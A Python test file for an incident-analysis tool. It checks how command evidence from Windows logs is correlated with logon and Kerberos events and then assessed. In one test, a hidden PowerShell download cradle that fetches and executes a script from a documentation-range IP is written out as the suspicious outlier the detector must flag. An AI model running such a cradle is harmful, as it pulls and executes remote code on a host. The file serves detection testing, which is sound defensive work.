"""Focused Stage B (B1 + B2) tests against real production producer shapes, strict attribution guards,
anti-circularity, variant-level deviations, drill-through/timeline/summary wiring, and end-to-end workspace."""
import base64
import json
from pathlib import Path

from voyager.analyzers.incident import command_evidence as ce
from voyager.analyzers.incident import command_correlation as cc
from voyager.analyzers.incident import command_assessment as ca
from voyager.analyzers.incident.temporal.vocab import (
    OUTCOME_ATTEMPT_SENT,
    OUTCOME_EFFECT,
    OUTCOME_FAILED,
)


def _b64_utf16(text: str) -> str:
    return base64.b64encode(text.encode("utf-16le")).decode("ascii")


def _make_explicit_row(
    *,
    subject="svc_ops",
    target="svc_backup",
    server="srv-01.example.test",
    process="powershell.exe",
    commands=None,
    gaps=None,
    count=None,
):
    cmds = list(commands or [])
    total = count if count is not None else sum(int(c.get("count") or 1) for c in cmds) + sum(
        int(g.get("count") or 0) for g in (gaps or [])
    )
    return {
        "target_server": server,
        "target_info": "",
        "subject_account": subject,
        "target_account": target,
        "process": process,
        "hosts": ["wkst-01.example.test"],
        "count": total,
        "commands": cmds,
        "command_gaps": list(gaps or []),
    }


def test_typed_occurrence_after_many_references_not_overlapping_aggregate():
    row = _make_explicit_row(commands=[dict(command="sync.exe", host="wkst-01.example.test", pid="100", t=500, count=1)])
    model = ce.build_command_evidence(None, {"explicit_targets": [row]})
    def event(key, t, user="svc_backup"):
        return dict(obs_id=key, kind="logon", subject_typ="account", subject_val=user,
                    target_typ="host", target_val=row["target_server"], outcome=OUTCOME_EFFECT,
                    source="auth", occurrences=[(t, t, 1)])
    events = [event(str(i), i) for i in range(260)] + [event("wrong", 505, "another"), event("match", 510)]
    cc.correlate_command_evidence(model, ev_model={"observations": events},
        kerberos_analysis={"kerb_failures": [dict(account="svc_backup", t0=1, t1=9999, count=300)]})
    corr = model["groups"][0]["correlation"]
    assert corr["correlated_failures"] == 0
    assert [m["ref_id"] for m in corr["observed_effects"]] == ["match"]


def test_shared_host_or_earlier_activity_cannot_prove_effect():
    row = _make_explicit_row(commands=[dict(command="sync.exe", host="wkst-01.example.test", pid="100", t=500, count=1)])
    model = ce.build_command_evidence(None, {"explicit_targets": [row]})
    events = [dict(obs_id=str(i), kind="logon", outcome=OUTCOME_EFFECT, accounts=[user],
                   hosts=[row["target_server"]], occurrences=[(t, t, 1)])
              for i, (user, t) in enumerate([("another", 505), ("svc_backup", 498)])]
    cc.correlate_command_evidence(model, ev_model={"observations": events})
    assert not model["groups"][0]["correlation"]["observed_effects"]


def test_b1_production_logon_rows_aggregate_and_failed_ep_never_prove_effect():
    """Real assemble.py logon_rows are aggregates {ok: int, bad: int, t0, t1}, NEVER per-event proofs.
    An episode titled 'Failed logon' or a Windows applocker allowed row must NEVER become observed_effect."""
    t0 = 1700001000.0
    ev = ce.build_command_evidence(
        None,
        {
            "explicit_targets": [
                _make_explicit_row(
                    subject="alice",
                    target="svc_db",
                    server="db-01.example.test",
                    commands=[
                        {
                            "command": "sqlcmd.exe -S 192.0.2.20 -Q 'SELECT 1'",
                            "host": "wkst-01.example.test",
                            "pid": "2200",
                            "t": t0,
                            "source": "win_sec",
                            "ref": "ref-sql-1",
                            "count": 1,
                        }
                    ],
                )
            ]
        },
    )
    # Real assemble.py:222 aggregate logon_rows shape
    logon_rows = [
        {
            "account": "svc_db",
            "host": "db-01.example.test",
            "ok": 5,
            "bad": 2,
            "locked": 0,
            "via": ["192.0.2.20"],
            "os_users": [],
            "codes": [],
            "after_lock": False,
            "sources": ["win_sec"],
            "t0": t0 - 3600.0,
            "t1": t0 + 3600.0,
        }
    ]
    # Episode with 'Failed logon' in title must NOT be classified as observed_effect
    out_eps = [
        {
            "id": "E1",
            "t": t0 + 5.0,
            "t1": t0 + 10.0,
            "source": "win_sec",
            "title": "Failed logon for svc_db on db-01.example.test",
            "hosts": ["db-01.example.test"],
            "ents": [{"typ": "user", "value": "svc_db"}, {"typ": "ip", "value": "192.0.2.20"}],
            "kind": "logon",
        }
    ]
    # Real win_match.py shape: applocker allowed is not a failure or remote effect
    windows_analysis = {
        "powershell_groups": [],
        "logon_chains": [],
        "applocker": [
            {"verdict": "allowed", "file_path": "sqlcmd.exe", "hosts": ["wkst-01.example.test"], "count": 1, "t0": t0, "t1": t0},
        ],
    }
    corr = cc.correlate_command_evidence(
        ev, out_eps=out_eps, logon_rows=logon_rows, windows_analysis=windows_analysis
    )
    g_id = ev["groups"][0]["group_id"]
    gc = corr["by_group"][g_id]
    assert gc["observed_effects"] == [], "aggregate logon_rows, failed-logon ep title, and allowed applocker must NOT prove observed_effect"
    assert gc["correlated_failures"] == 0, "aggregate logon_rows must NOT count as correlated per-instance failures"


def test_late_attempt_correlates_to_the_original_launch_not_the_nearest_other_process():
    from voyager.analyzers.incident import kerberos, process_lineage
    from test_kerberos import ExplicitTargetCommandTest as E
    events = [E.launch(10, "runas.exe example"), E.explicit(12), E.explicit(500)]
    for i in range(1, 6):
        events.extend([E.launch(i * 50, "runas.exe example", pid=str(7000 + i)),
                       E.explicit(i * 50 + 1, pid=str(7000 + i))])
    ka = kerberos.analyze_kerberos(raw_events=events)
    ev = ce.build_command_evidence(None, ka)
    obs = {"obs_id": "late", "kind": "logon", "subject_typ": "account", "subject_val": "bob",
           "target_typ": "host", "target_val": "app02.example", "outcome": OUTCOME_FAILED,
           "occurrences": [(502, 502, 1, "proof")]}
    corr = cc.correlate_command_evidence(ev, ev_model={"observations": [obs]})
    group, = ev["groups"]
    assert group["process_instances"] == 6 and group["attempts"] == 7
    assert group["correlation"]["correlated_failures"] == 1
    process_lineage.reconstruct_process_lineage(None, ev, correlations=corr)
    assert [r["pid"] for r in group["process_lineage"]["trees"] if "correlated_failure" in r["why_sampled"]] == ["6700"]


def test_b1_distant_unrelated_failures_do_not_trigger_malfunction():
    """Unrelated failures hours away for the same account/host must NOT be summed into correlated_failures."""
    t0 = 1700010000.0
    ev = ce.build_command_evidence(
        None,
        {
            "explicit_targets": [
                _make_explicit_row(
                    subject="jdoe",
                    target="svc_share",
                    server="files.example.test",
                    process="net.exe",
                    commands=[
                        {
                            "command": "net.exe use \\\\files.example.test\\share",
                            "host": "wkst-02.example.test",
                            "pid": "2001",
                            "t": t0,
                            "source": "win_sec",
                            "ref": "net-1",
                            "count": 1,
                        }
                    ],
                )
            ]
        },
    )
    # Distant failures 6 hours earlier (outside concrete per-instance window)
    ka = {
        "kerb_failures": [
            {"account": "svc_share", "host": "wkst-02.example.test", "count": 20, "t0": t0 - 21600.0, "t1": t0 - 21000.0},
        ]
    }
    ev_model = {
        "observations": [
            {
                "obs_id": "obs-fail-old",
                "kind": "auth_fail",
                "outcome": OUTCOME_FAILED,
                "source": "win_sec",
                "subject": ("account", "svc_share"),
                "target": ("host", "wkst-02.example.test"),
                "accounts": ["svc_share"],
                "hosts": ["wkst-02.example.test"],
                "occurrences": [(t0 - 20000.0, t0 - 20000.0, 10)],
            }
        ]
    }
    corr = cc.correlate_command_evidence(ev, ev_model=ev_model, kerberos_analysis=ka)
    ca.assess_command_evidence(ev, corr)
    g = ev["groups"][0]
    assert g["correlation"]["correlated_failures"] == 0
    assert g["assessment"]["category"] != "malfunction"


def test_b1_ev_model_concrete_effect_and_non_clear_cred_not_leak():
    """Real ev_model OUTCOME_EFFECT within concrete per-instance interval proves observed_effect;
    non-clear credential rows (e.g. 'token' or 'not_clear') must NOT imply leaked password exposure."""
    t0 = 1700020000.0
    ev = ce.build_command_evidence(
        None,
        {
            "explicit_targets": [
                _make_explicit_row(
                    subject="alice",
                    target="svc_app",
                    server="app-02.example.test",
                    commands=[
                        {
                            "command": "schtasks.exe /s app-02.example.test /run /tn Sync",
                            "host": "wkst-01.example.test",
                            "pid": "3100",
                            "t": t0,
                            "source": "win_sec",
                            "ref": "ref-st-1",
                            "count": 1,
                        }
                    ],
                )
            ]
        },
    )
    ev_model = {
        "observations": [
            {
                "obs_id": "obs-logon-ok",
                "kind": "logon_success",
                "outcome": OUTCOME_EFFECT,
                "source": "win_sec",
                "subject": ("account", "svc_app"),
                "target": ("host", "app-02.example.test"),
                "accounts": ["svc_app"],
                "hosts": ["app-02.example.test"],
                "occurrences": [(t0 + 15.0, t0 + 15.0, 1)],
            },
            {
                "obs_id": "obs-attempt-only",
                "kind": "explicit_cred",
                "outcome": OUTCOME_ATTEMPT_SENT,
                "source": "win_sec",
                "subject": ("account", "svc_app"),
                "target": ("host", "app-02.example.test"),
                "accounts": ["svc_app"],
                "hosts": ["app-02.example.test"],
                "occurrences": [(t0 + 1.0, t0 + 1.0, 1)],
            },
        ]
    }
    # Non-clear cred (token / non_secret) must NOT be treated as leaked clear password
    model = {
        "creds": [
            {"n": "K1", "account": "svc_app", "verdict": "token", "t0": t0 - 50.0},
            {"n": "K2", "account": "svc_app", "verdict": "masked", "t0": t0 - 40.0},
        ]
    }
    corr = cc.correlate_command_evidence(ev, ev_model=ev_model, model=model)
    gc = corr["by_group"][ev["groups"][0]["group_id"]]
    assert gc["exposure_refs"] == [], "non-clear credentials must not imply clear password leak"
    assert len(gc["observed_effects"]) == 1
    assert gc["observed_effects"][0]["ref_id"] == "obs-logon-ok"


def test_b2_no_circular_malice_on_repeated_encoded_benign_and_4648_periodic_not_insecure_alone():
    """1) Repeated periodic encoded benign maintenance must NOT be called high malicious likelihood.
    2) Periodic 4648 WITHOUT proven clear exposure must NOT be called insecure_automation.
    3) Malfunction WITH proven clear exposure must keep security_risk == 'high' (never lowered because failed)."""
    t_base = 1700030000.0
    # 1. Repeated encoded benign maintenance (identical 6x periodic)
    enc_benign = _b64_utf16("Get-Service -Name Spooler | Select-Object Status")
    enc_cmds = [
        {
            "command": f"powershell.exe -EncodedCommand {enc_benign}",
            "host": "srv-maint.example.test",
            "pid": str(5000 + i),
            "t": t_base + i * 300.0,
            "source": "win_sec",
            "ref": f"enc-maint-{i}",
            "count": 1,
        }
        for i in range(6)
    ]
    # 2. Periodic 4648 with NO clear credential exposure
    plain_periodic = [
        {
            "command": "robocopy.exe C:\\Src \\\\files.example.test\\dst /MIR",
            "host": "srv-sync.example.test",
            "pid": str(6000 + i),
            "t": t_base + i * 300.0,
            "source": "win_sec",
            "ref": f"sync-{i}",
            "count": 1,
        }
        for i in range(6)
    ]
    # 3. Failing command WITH proven clear password exposure -> malfunction, security_risk stays HIGH
    fail_exposed = [
        {
            "command": "net.exe use \\\\broken.example.test\\share",
            "host": "wkst-fail.example.test",
            "pid": str(7000 + i),
            "t": t_base + 5000.0 + i * 5.0,
            "source": "win_sec",
            "ref": f"fexp-{i}",
            "count": 1,
        }
        for i in range(4)
    ]

    ka = {
        "explicit_targets": [
            _make_explicit_row(subject="svc_maint", target="svc_mon", server="srv-maint.example.test", process="powershell.exe", commands=enc_cmds),
            _make_explicit_row(subject="svc_sync", target="svc_dst", server="files.example.test", process="robocopy.exe", commands=plain_periodic),
            _make_explicit_row(subject="jdoe", target="svc_leaked", server="broken.example.test", process="net.exe", commands=fail_exposed),
        ],
    }
    ev_model = {
        "observations": [
            {
                "obs_id": f"obs-fail-{i}",
                "kind": "auth_fail",
                "outcome": OUTCOME_FAILED,
                "source": "win_sec",
                "subject": ("account", "svc_leaked"),
                "target": ("host", "wkst-fail.example.test"),
                "accounts": ["svc_leaked"],
                "hosts": ["wkst-fail.example.test"],
                "occurrences": [(t_base + 5000.0 + i * 5.0 + 1.0, t_base + 5000.0 + i * 5.0 + 1.0, 1)],
            }
            for i in range(4)
        ]
    }
    model = {
        "creds": [
            {"n": "K1", "account": "svc_leaked", "verdict": "clear", "t0": t_base + 1000.0},
        ]
    }
    ev = ce.build_command_evidence(None, ka)
    corr = cc.correlate_command_evidence(ev, ev_model=ev_model, kerberos_analysis=ka, model=model)
    ca.assess_command_evidence(ev, corr)

    by_host = {g["host"]: g["assessment"] for g in ev["groups"]}
    # Repeated benign encoded maintenance must NOT be high malicious likelihood
    assert by_host["srv-maint.example.test"]["malicious_likelihood"] != "high"
    # Periodic 4648 without proven exposure must NOT be insecure_automation
    assert by_host["srv-sync.example.test"]["category"] != "insecure_automation"
    # The rapid burst has overlapping candidate launches. Only one failure is unique.
    assert by_host["wkst-fail.example.test"]["category"] != "malfunction"
    # Add a same-host session witness for each failure; now attribution is unambiguous.
    for i, (cmd, event) in enumerate(zip(fail_exposed, ev_model["observations"])):
        cmd["_local_session"] = hex(100 + i)
        event["session_id"] = str(100 + i)
    ev = ce.build_command_evidence(None, ka)
    corr = cc.correlate_command_evidence(ev, ev_model=ev_model, kerberos_analysis=ka, model=model)
    ca.assess_command_evidence(ev, corr)
    by_host = {g["host"]: g["assessment"] for g in ev["groups"]}
    # Malfunction with clear exposure keeps security_risk == "high"
    assert by_host["wkst-fail.example.test"]["category"] == "malfunction"
    assert by_host["wkst-fail.example.test"]["security_risk"] == "high"


def test_b2_single_outlier_amid_repeats_detected_as_variant_deviation():
    """Single suspicious outlier amid repeated benign commands must be flagged as a variant deviation."""
    t_base = 1700040000.0
    cmds = [
        {
            "command": "powershell.exe -File C:\\Scripts\\health.ps1",
            "host": "wkst-out.example.test",
            "pid": str(8000 + i),
            "t": t_base + i * 600.0,
            "source": "win_sec",
            "ref": f"h-{i}",
            "count": 1,
        }
        for i in range(6)
    ] + [
        {
            "command": "powershell.exe -ep bypass -w hidden -c \"IEX (New-Object Net.WebClient).DownloadString('http://192.0.2.77/p.ps1')\"",
            "host": "wkst-out.example.test",
            "pid": "8999",
            "t": t_base + 4200.0,
            "source": "win_sec",
            "ref": "h-outlier",
            "count": 1,
        }
    ]
    ev = ce.build_command_evidence(
        None,
        {"explicit_targets": [_make_explicit_row(subject="ops", target="adm", server="app.example.test", commands=cmds)]},
    )
    corr = cc.correlate_command_evidence(ev)
    ca.assess_command_evidence(ev, corr)
    susp_g = [g for g in ev["groups"] if g["suspicious_variants"] > 0][0]
    a = susp_g["assessment"]
    assert a["category"] == "unauthorized_or_suspicious"
    assert a["malicious_likelihood"] in ("moderate", "high")
    assert a["variant_deviations"], "must record concrete variant-level deviation explanation"


def test_b2_end_to_end_synthetic_workspace_report_answers_timeline_ui(tmp_path):
    """Realistic synthetic producer -> workspace snapshot -> narrative, answers summary, timeline markers,
    UI JS wiring, PDF, workbook, and sanitized digest."""
    import sys
    root = Path(__file__).resolve().parents[1]
    if str(root / "tests") not in sys.path:
        sys.path.insert(0, str(root / "tests"))
    from test_mapper_stream import stream_copy
    from test_one_report import build_one
    from test_workspace import analyze
    from voyager.analyzers.incident import workspace
    from voyager.sources import digest as dg

    src = tmp_path / "src"
    build_one(src)
    ed = tmp_path / "case"
    stream_copy(src, ed)
    out = tmp_path / "out"
    out.mkdir()
    analyze(ed, out)
    snap = workspace.read(ed)

    assert "command_evidence" in snap
    assert "assessment" in snap["command_evidence"]
    # Verify UI JS actually wires timeline_markers and drill-through evidence/alternatives/contradictions
    tl_js = (root / "app/static/js/workspace/timeline.js").read_text(encoding="utf-8")
    dock_js = (root / "app/static/js/workspace/dock-creds.js").read_text(encoding="utf-8")
    assert "timeline_markers" in tl_js, "timeline.js must actually render command_evidence.assessment.timeline_markers"
    assert "alternatives" in dock_js and "contradicting_evidence" in dock_js and "supporting_evidence" in dock_js
    assert "matches" in dock_js and "temporal_relation" in dock_js

    # Verify digest has zero raw secrets/hosts and contains sanitized assessment counts when groups exist
    lines = dg._command_evidence_lines(snap["command_evidence"])
    assert "%" not in json.dumps(snap["command_evidence"].get("assessment") or {})
    if snap["command_evidence"].get("groups"):
        assert any("Command assessment" in ln for ln in lines)


def test_shared_auth_witness_requires_one_compatible_attempt():
    rows = [_make_explicit_row(commands=[dict(command='sync.exe', host=host, t=500, pid='501', ref=host)])
            for host in ('one.example.com', 'two.example.com')]
    result = ce.build_command_evidence(None, {'explicit_targets': rows})
    event = dict(obs_id='match', kind='logon', subject_typ='account', subject_val='svc_backup',
                 target_typ='host', target_val=rows[0]['target_server'], outcome=OUTCOME_EFFECT,
                 source='auth', occurrences=[(510, 510, 1)])
    cc.correlate_command_evidence(result, ev_model={'observations': [event]})
    assert len(result['groups']) == 2
    for g in result['groups']:
        assert not g['correlation']['observed_effects'] and g['correlation']['context_references']


def test_drill_through_distinguishes_target_info():
    rows = [dict(_make_explicit_row(commands=[dict(command='sync.exe', host='one.example.com', pid='90', t=50, count=i)]),
                 target_info=str(i)) for i in (1, 3)]
    result = ce.build_command_evidence(None, {'explicit_targets': rows})
    for row in rows:
        ex = row['command_summary']['explicit_id']
        g, = [g for g in result['groups'] if ex in g['explicit_ids']]
        assert g['attempts'] == g['variants'][0]['attempts'] == row['count']


def test_marker_uses_exception_time_inside_one_group():
    cmds = [dict(command='sync.exe --job ' + ('12345' if i < 10 else '45678'), pid=str(100+i), t=500+i) for i in range(11)]
    result = ce.build_command_evidence(None, {'explicit_targets': [_make_explicit_row(commands=cmds)]})
    g, = result['groups']
    assert g['exception_variants'] == 1
    assert ca.assess_command_evidence(result)['timeline_markers'][0]['t'] == 510


def test_cards_keep_all_findings_and_no_internal_stage(monkeypatch):
    from voyager.analyzers import incident
    from voyager.analyzers.incident.workspace.answers import _structured_answers
    monkeypatch.setattr(incident, 'summary', lambda *args: [])
    h = [{'group_id': 'CG-' + str(i)} for i in range(7)]
    result = _structured_answers({}, {'steps': []}, {'all': [], 'groups': []}, account_profiles={},
                                 command_evidence={'assessment': {'highlights': h, 'parent_unknown_groups': 1}})
    assert 'CG-6' in str(result) and 'Stage C' not in str(result)


def test_known_parent_alternative_is_not_unknown():
    g = {'periodicity': 'periodic', 'group_id': 'CG-1', 'process_instances': 3}
    a = ca._assess_group(g, {'parent_context': {'parent_known': True}}, {}, 3)
    assert a['parent_known'] and 'tree unknown' not in str(a['alternatives'])
